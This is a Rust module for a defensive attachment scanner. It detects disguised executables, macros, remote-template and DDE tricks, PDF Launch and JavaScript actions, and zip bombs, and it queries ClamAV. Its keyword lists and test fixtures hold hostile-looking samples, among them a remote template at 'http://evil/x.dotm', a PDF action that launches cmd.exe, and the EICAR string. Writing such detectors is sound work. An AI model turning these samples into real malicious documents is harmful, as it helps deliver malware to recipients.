//! Looks into attached files. What counts is the content, not the name.
//!
//! Nothing is run or opened by other programs here, and nothing leaves this
//! computer. If the virus scanner ClamAV is running, it is asked as well.

use crate::safety::extension;
use crate::{t, zip};
use serde::{Deserialize, Serialize};
#[cfg(unix)]
use std::io::{Read, Write};
#[cfg(unix)]
use std::time::Duration;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Default)]
pub enum Verdict {
    #[default]
    Clean,
    /// Something to know, but nothing bad was found.
    Note,
    Careful,
    Danger,
}

#[derive(Serialize, Deserialize, Clone, Debug, PartialEq)]
pub enum Why {
    Program,
    Disguised,
    /// Really another kind of file.
    Other(String),
    TwoEndings,
    Macro,
    Script,
    Launch,
    Fetches,
    Object,
    Login,
    Inside(String),
    Bomb,
    Locked,
    Virus(String),
}

impl Why {
    pub fn verdict(&self) -> Verdict {
        match self {
            Why::Locked => Verdict::Note,
            Why::Other(_) | Why::Macro | Why::Script => Verdict::Careful,
            _ => Verdict::Danger,
        }
    }

    pub fn text(&self) -> String {
        match self {
            Why::Program => t("Kann Programme starten", "Can start programs").into(),
            Why::Disguised => t("Ein Programm, das sich als andere Datei ausgibt", "A program that pretends to be another file").into(),
            Why::Other(k) => t("Der Name passt nicht zum Inhalt, in Wahrheit: {}", "The name does not match the content, really: {}").replace("{}", k),
            Why::TwoEndings => t("Zwei Endungen, um ein Programm zu verstecken", "Two endings to hide a program").into(),
            Why::Macro => t("Enthält Makros", "Contains macros").into(),
            Why::Script => t("Enthält ein Skript", "Contains a script").into(),
            Why::Launch => t("Will beim Öffnen ein Programm starten", "Wants to start a program when opened").into(),
            Why::Fetches => t("Lädt beim Öffnen heimlich etwas nach", "Secretly loads something when opened").into(),
            Why::Object => t("Enthält ein verstecktes Objekt", "Contains a hidden object").into(),
            Why::Login => t("Fragt nach einem Passwort, wahrscheinlich eine Falle", "Asks for a password, probably a trap").into(),
            Why::Inside(n) => t("Darin steckt ein Programm: {}", "A program is inside: {}").replace("{}", n),
            Why::Bomb => t("Würde sich beim Entpacken riesig aufblähen", "Would grow enormously when unpacked").into(),
            Why::Locked => t("Mit Passwort geschützt, der Inhalt lässt sich nicht prüfen", "Protected by a password, the content cannot be checked").into(),
            Why::Virus(n) => t("Virus gefunden: {}", "Virus found: {}").replace("{}", n),
        }
    }
}

pub fn worst(l: &[Why]) -> Verdict {
    l.iter().map(Why::verdict).max().unwrap_or_default()
}

#[derive(Clone, Copy, PartialEq, Debug)]
pub enum Real {
    Program,
    Pdf,
    Picture,
    Zip,
    Ole,
    Rtf,
    Archive,
    Page,
    Other,
}

fn has(d: &[u8], what: &[u8]) -> bool {
    !what.is_empty() && d.windows(what.len()).any(|w| w == what)
}

fn has_word(low: &str, words: &[&str]) -> bool {
    words.iter().any(|w| low.contains(w))
}

/// The kind of a file by its first bytes.
pub fn real(d: &[u8]) -> Real {
    let s = |x: &[u8]| d.starts_with(x);
    let pe = s(b"MZ") && d.len() > 64 && {
        let at = u32::from_le_bytes([d[60], d[61], d[62], d[63]]) as usize;
        d.get(at..at.saturating_add(4)) == Some(b"PE\0\0") || d.len() > 512
    };
    if pe || s(b"\x7fELF") || s(b"\xca\xfe\xba\xbe") || s(b"\xcf\xfa\xed\xfe") || s(b"\xce\xfa\xed\xfe") || s(b"\x4c\0\0\0\x01\x14\x02\0") || s(b"dex\n") || s(b"\xe4\x52\x5c\x7b\x8c\xd8\xa7\x4d") {
        return Real::Program;
    }
    if s(b"\x89PNG") || s(b"\xff\xd8\xff") || s(b"GIF8") || (s(b"RIFF") && d.get(8..12) == Some(b"WEBP")) {
        return Real::Picture;
    }
    if s(b"PK\x03\x04") || s(b"PK\x05\x06") {
        return Real::Zip;
    }
    if s(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1") {
        return Real::Ole;
    }
    if s(b"Rar!") || s(b"7z\xbc\xaf\x27\x1c") || s(b"MSCF") || s(b"\x1f\x8b") || s(b"\xfd7zXZ") || s(b"BZh") || d.get(0x8001..0x8006) == Some(b"CD001") {
        return Real::Archive;
    }
    let head = &d[..d.len().min(1024)];
    if has(head, b"%PDF-") {
        return Real::Pdf;
    }
    if head.trim_ascii_start().starts_with(b"{\\rt") {
        return Real::Rtf;
    }
    let low = String::from_utf8_lossy(head).to_lowercase();
    let low = low.trim_start_matches(['\u{feff}', ' ', '\r', '\n', '\t']);
    if ["<!doctype html", "<html", "<svg", "<script", "<head", "<body"].iter().any(|p| low.starts_with(p)) || low.starts_with("<?xml") && has_word(low, &["<svg", "<html"]) {
        return Real::Page;
    }
    Real::Other
}

const HARMLESS: &[&str] = &["pdf", "jpg", "jpeg", "png", "gif", "webp", "txt", "csv", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "odt", "ods", "rtf", "mp3", "mp4", "zip"];

/// Checks one file. The reasons are sorted, the worst comes first.
pub fn check(name: &str, d: &[u8]) -> Vec<Why> {
    let mut r = std::panic::catch_unwind(|| look(name, d)).unwrap_or_default();
    r.sort_by_key(|w| std::cmp::Reverse(w.verdict()));
    r
}

fn look(name: &str, d: &[u8]) -> Vec<Why> {
    let mut r = Vec::new();
    let e = extension(name);
    let kind = real(d);
    if crate::safety::dangerous_file(name) {
        r.push(Why::Program);
        let stem = name.trim_end_matches(['.', ' ']).rsplit_once('.').map(|x| x.0).unwrap_or_default();
        if HARMLESS.contains(&extension(stem).as_str()) {
            r.push(Why::TwoEndings);
        }
    } else if kind == Real::Program {
        r.push(Why::Disguised);
    }
    // The test file that every virus scanner has to find.
    if has(&d[..d.len().min(200)], b"$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$") {
        r.push(Why::Virus("EICAR".into()));
    }
    let plain = matches!(e.as_str(), "pdf" | "jpg" | "jpeg" | "png" | "gif" | "webp" | "txt" | "csv");
    let other = match kind {
        Real::Page => Some("HTML"),
        Real::Zip => Some("ZIP"),
        Real::Archive => Some("RAR, 7z, GZ"),
        Real::Ole => Some("Office"),
        Real::Rtf => Some("RTF"),
        _ => None,
    };
    if let (true, Some(o)) = (plain, other) {
        r.push(Why::Other(o.into()));
    }
    match kind {
        Real::Zip => archive(d, &mut r),
        Real::Ole => office(d, &mut r),
        Real::Pdf => pdf(d, &mut r),
        Real::Rtf => {
            let low = String::from_utf8_lossy(&d[..d.len().min(8_000_000)]).to_lowercase();
            if has_word(&low, &["\\objupdate", "\\objautlink", "\\ddeauto"]) {
                r.push(Why::Fetches);
            } else if low.contains("\\objdata") {
                r.push(Why::Object);
            }
        }
        Real::Page => {
            let low = String::from_utf8_lossy(&d[..d.len().min(8_000_000)]).to_lowercase();
            if has_word(&low, &["type=\"password\"", "type='password'", "type=password"]) {
                r.push(Why::Login);
            }
            if has_word(&low, &["<script", "javascript:", "onload=", "onerror="]) {
                r.push(Why::Script);
            }
        }
        // The names inside a RAR file are readable without unpacking it.
        Real::Archive if d.starts_with(b"Rar!") => {
            let low = String::from_utf8_lossy(&d[..d.len().min(4_000_000)]).to_lowercase();
            if has_word(&low, &[".exe", ".scr", ".vbs", ".lnk", ".cmd"]) {
                r.push(Why::Inside("RAR".into()));
            }
        }
        _ => {}
    }
    r
}

/// Text the way Office files store names.
fn wide(s: &str) -> Vec<u8> {
    s.encode_utf16().flat_map(u16::to_le_bytes).collect()
}

fn office(d: &[u8], r: &mut Vec<Why>) {
    if has(d, &wide("_VBA_PROJECT")) || has(d, b"Attribut\0e VB_") {
        r.push(Why::Macro);
    }
    if has(d, &wide("EncryptedPackage")) {
        r.push(Why::Locked);
    }
    if has(d, &wide("Equation Native")) || has(d, &wide("\u{1}Ole10Native")) {
        r.push(Why::Object);
    }
}

fn archive(d: &[u8], r: &mut Vec<Why>) {
    let Some(l) = zip::list(d) else { return };
    if l.iter().any(|x| x.locked) {
        r.push(Why::Locked);
    }
    let (size, packed) = l.iter().fold((0u64, 0u64), |a, x| (a.0 + x.size, a.1 + x.packed));
    if size > 1_000_000_000 && size / packed.max(1) > 100 {
        r.push(Why::Bomb);
    }
    let doc = l.iter().any(|x| x.name == "[Content_Types].xml");
    if let Some(x) = l.iter().find(|x| crate::safety::dangerous_file(&x.name)) {
        r.push(Why::Inside(crate::util::file_name(&x.name)));
    }
    if l.iter().any(|x| x.name.to_lowercase().ends_with("vbaproject.bin") || x.name.starts_with("Basic/") && !x.name.ends_with('/') && !x.name.ends_with("script-lc.xml")) {
        r.push(Why::Macro);
    }
    if !doc {
        return;
    }
    if l.iter().any(|x| x.name.contains("/embeddings/oleObject")) {
        r.push(Why::Object);
    }
    let mut left = 20_000_000usize;
    for x in l.iter().filter(|x| x.name.ends_with("settings.xml.rels") || x.name == "word/_rels/document.xml.rels" || x.name == "word/document.xml") {
        let Some(b) = zip::get(d, x, left) else { continue };
        left = left.saturating_sub(b.len());
        let low = String::from_utf8_lossy(&b).to_lowercase();
        let away = low.split("<relationship ").any(|p| has_word(p, &["/attachedtemplate\"", "/oleobject\"", "/frame\""]) && p.contains("targetmode=\"external\""));
        if away || has_word(&low, &["ddeauto", "ms-msdt:"]) {
            r.push(Why::Fetches);
            break;
        }
    }
}

fn pdf(d: &[u8], r: &mut Vec<Why>) {
    let mut text = Vec::new();
    let mut left = 30_000_000usize;
    let mut i = 0;
    // Everything outside the streams, plus the streams that hold objects.
    while let Some(n) = d[i..].windows(6).position(|w| w == b"stream").map(|n| n + i) {
        text.extend(&d[i..n]);
        text.push(b' ');
        let head = &d[n.saturating_sub(600).max(i)..n];
        let start = n + 6 + d[n + 6..].iter().take(2).take_while(|c| matches!(c, b'\r' | b'\n')).count();
        let end = d[start..].windows(9).position(|w| w == b"endstream").map_or(d.len(), |e| e + start);
        if has(head, b"ObjStm") && left > 0 {
            let out = match miniz_oxide::inflate::decompress_to_vec_zlib_with_limit(&d[start..end], left) {
                Ok(o) => o,
                Err(e) => e.output,
            };
            left = left.saturating_sub(out.len());
            text.extend(&out);
            text.push(b' ');
        }
        i = (end + 9).min(d.len());
    }
    text.extend(&d[i..]);
    // Names can be written with numbers instead of letters.
    let mut names = Vec::new();
    let mut it = text.iter().enumerate().filter(|(_, c)| **c == b'/').map(|(i, _)| i + 1).peekable();
    while let Some(at) = it.next() {
        let mut n = Vec::new();
        let mut j = at;
        while n.len() < 20 {
            match text.get(j) {
                Some(b'#') => {
                    let h = text.get(j + 1..j + 3).and_then(|h| std::str::from_utf8(h).ok()).and_then(|h| u8::from_str_radix(h, 16).ok());
                    let Some(c) = h else { break };
                    n.push(c);
                    j += 3;
                }
                Some(c) if c.is_ascii_alphanumeric() => {
                    n.push(*c);
                    j += 1;
                }
                _ => break,
            }
        }
        names.push(n);
        let _ = it.peek();
    }
    let any = |w: &[u8]| names.iter().any(|n| n == w);
    if any(b"Launch") {
        r.push(Why::Launch);
    }
    if any(b"JavaScript") || any(b"JS") {
        r.push(Why::Script);
    }
    if any(b"Encrypt") {
        r.push(Why::Locked);
    }
}

#[cfg(unix)]
const CLAM: &[&str] = &["/run/clamd.scan/clamd.sock", "/run/clamav/clamd.ctl", "/var/run/clamav/clamd.ctl", "/run/clamav/clamd.sock", "/run/clamd/clamd.sock"];

/// Asks the virus scanner of this computer. Nothing if none is running,
/// otherwise the name of what was found or an empty text.
pub fn clam(d: &[u8]) -> Option<String> {
    #[cfg(windows)]
    return crate::win::scan(d);
    #[cfg(unix)]
    CLAM.iter().find_map(|p| ask(std::path::Path::new(p), d))
}

#[cfg(unix)]
fn ask(p: &std::path::Path, d: &[u8]) -> Option<String> {
    let mut s = std::os::unix::net::UnixStream::connect(p).ok()?;
    s.set_read_timeout(Some(Duration::from_secs(60))).ok()?;
    s.set_write_timeout(Some(Duration::from_secs(20))).ok()?;
    s.write_all(b"zINSTREAM\0").ok()?;
    for c in d.chunks(64 * 1024) {
        s.write_all(&(c.len() as u32).to_be_bytes()).ok()?;
        s.write_all(c).ok()?;
    }
    s.write_all(&[0; 4]).ok()?;
    let mut a = Vec::new();
    s.take(2_000).read_to_end(&mut a).ok()?;
    let a = crate::util::clean(&String::from_utf8_lossy(&a).replace('\0', ""));
    let a = a.trim().trim_start_matches("stream:").trim();
    if a == "OK" {
        return Some(String::new());
    }
    a.strip_suffix("FOUND").map(|n| crate::util::cut(n.trim(), 100)).filter(|n| !n.is_empty())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn exe() -> Vec<u8> {
        let mut e = vec![0; 700];
        e[..2].copy_from_slice(b"MZ");
        e
    }

    #[test]
    fn content_counts() {
        assert_eq!(check("Rechnung.pdf", &exe()), [Why::Disguised]);
        assert_eq!(check("Rechnung.pdf.exe", &exe()), [Why::Program, Why::TwoEndings]);
        assert_eq!(check("a.pdf", b"<html><form><input type=\"password\"></form>")[0], Why::Login);
        assert_eq!(check("Foto.jpg", b"\xff\xd8\xff\xe0 abc"), []);
        // A picture under the name of another picture format is harmless.
        assert_eq!(check("Foto.jpg", b"\x89PNG\r\n"), []);
        assert_eq!(check("notiz.txt", b"MZ is a town"), []);
        assert_eq!(check("x.txt", b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")[0], Why::Virus("EICAR".into()));
    }

    #[test]
    fn archives_and_office() {
        assert_eq!(check("a.zip", &zip::make(&[("b/Rechnung.js", b"x")])), [Why::Inside("Rechnung.js".into())]);
        assert_eq!(check("a.zip", &zip::make(&[("b.txt", b"x")])), []);
        let ok = [("[Content_Types].xml", &b"<x/>"[..]), ("word/document.xml", b"<w:t>Hallo</w:t>")];
        assert_eq!(check("a.docx", &zip::make(&ok)), []);
        let mut m = ok.to_vec();
        m.push(("word/vbaProject.bin", b"x"));
        assert_eq!(check("a.docx", &zip::make(&m)), [Why::Macro]);
        let mut f = ok.to_vec();
        f.push(("word/_rels/settings.xml.rels", br#"<Relationship Type="http://x/attachedTemplate" Target="http://evil/x.dotm" TargetMode="External"/>"#));
        assert_eq!(check("a.docx", &zip::make(&f)), [Why::Fetches]);
        // Links in a document also point outside, that is normal.
        let mut l = ok.to_vec();
        l.push(("word/_rels/document.xml.rels", br#"<Relationship Type="http://x/hyperlink" Target="http://a.de" TargetMode="External"/><Relationship Type="http://x/styles" Target="styles.xml"/>"#));
        assert_eq!(check("a.docx", &zip::make(&l)), []);
        assert_eq!(check("a.rtf", b"{\\rtf1 {\\object\\objupdate}}"), [Why::Fetches]);
    }

    #[test]
    fn pdf_files() {
        assert_eq!(check("a.pdf", b"%PDF-1.4 1 0 obj <</Type/Catalog/OpenAction 3 0 R>> endobj"), []);
        assert_eq!(check("a.pdf", b"%PDF-1.4 1 0 obj <</S/J#61vaScript/JS(app.alert(1))>>"), [Why::Script]);
        assert_eq!(check("a.pdf", b"%PDF-1.4 <</S /Launch /F (cmd.exe)>>"), [Why::Launch]);
        let z = miniz_oxide::deflate::compress_to_vec_zlib(b"<</S/JavaScript>>", 6);
        let p = |k: &[u8]| [b"%PDF-1.5 2 0 obj <</Type/", k, b"/Filter/FlateDecode>> stream\r\n", &z, b"\nendstream endobj"].concat();
        assert_eq!(check("a.pdf", &p(b"ObjStm")), [Why::Script]);
        // Text on a page is no script.
        assert_eq!(check("a.pdf", &p(b"XObject")), []);
    }

    #[test]
    fn damage_does_no_harm() {
        let z = miniz_oxide::deflate::compress_to_vec_zlib(b"<</S/JavaScript>>", 6);
        let p = [&b"%PDF-1.5 /J#6 2 0 obj <</Type/ObjStm>> stream\r\n"[..], &z, b"\nendstream /#"].concat();
        for i in 0..p.len() {
            let _ = look("a.pdf", &p[..i]);
            let mut x = p.clone();
            x[i] ^= 0x81;
            let _ = look("a.pdf", &x);
        }
    }

    #[test]
    #[cfg(unix)]
    fn asks_the_virus_scanner() {
        let p = std::env::temp_dir().join(format!("clam-{}", std::process::id()));
        let _ = std::fs::remove_file(&p);
        let l = std::os::unix::net::UnixListener::bind(&p).unwrap();
        let h = std::thread::spawn(move || {
            for a in ["stream: OK\0", "stream: Win.Test.EICAR_HDB-1 FOUND\0"] {
                let (mut s, _) = l.accept().unwrap();
                let mut b = [0; 10 + 4 + 5 + 4];
                s.read_exact(&mut b).unwrap();
                assert_eq!(&b, b"zINSTREAM\0\0\0\0\x05hallo\0\0\0\0");
                s.write_all(a.as_bytes()).unwrap();
            }
        });
        assert_eq!(ask(&p, b"hallo"), Some(String::new()));
        assert_eq!(ask(&p, b"hallo"), Some("Win.Test.EICAR_HDB-1".into()));
        h.join().unwrap();
        assert_eq!(ask(&p, b"hallo"), None);
        let _ = std::fs::remove_file(&p);
    }
}
